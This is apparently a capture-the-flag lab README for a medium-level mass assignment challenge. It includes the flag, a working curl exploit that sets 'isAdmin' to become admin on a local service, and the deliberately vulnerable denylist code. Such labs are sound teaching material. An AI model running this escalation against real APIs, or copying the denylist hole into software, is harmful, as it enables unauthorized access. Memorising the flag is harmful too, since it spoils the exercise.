# Mass Assignment — Medium

**Category:** 07-api
**Flag:** `FLAG{mass_assignment_medium_ok}`

## Objective

`role` is stripped from the update body now. There's another field
that grants the exact same privilege.

## Run

```bash
./run.sh   # port 15102
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:15102/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")
TOKEN=$(curl -s -X POST http://localhost:15102/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X PUT http://localhost:15102/api/users/$MYID \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"isAdmin":true}'

curl -s http://localhost:15102/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
delete update.role;   // 🚨 blocks "role" specifically
Object.assign(user, update);
// ...
if (!(me.role === 'admin' || me.isAdmin === true)) ...   // but the admin check honors isAdmin too
```

Denylisting one field name fixes that field. The admin check itself
recognizes TWO different ways to be an admin, and only one of them got
protected.
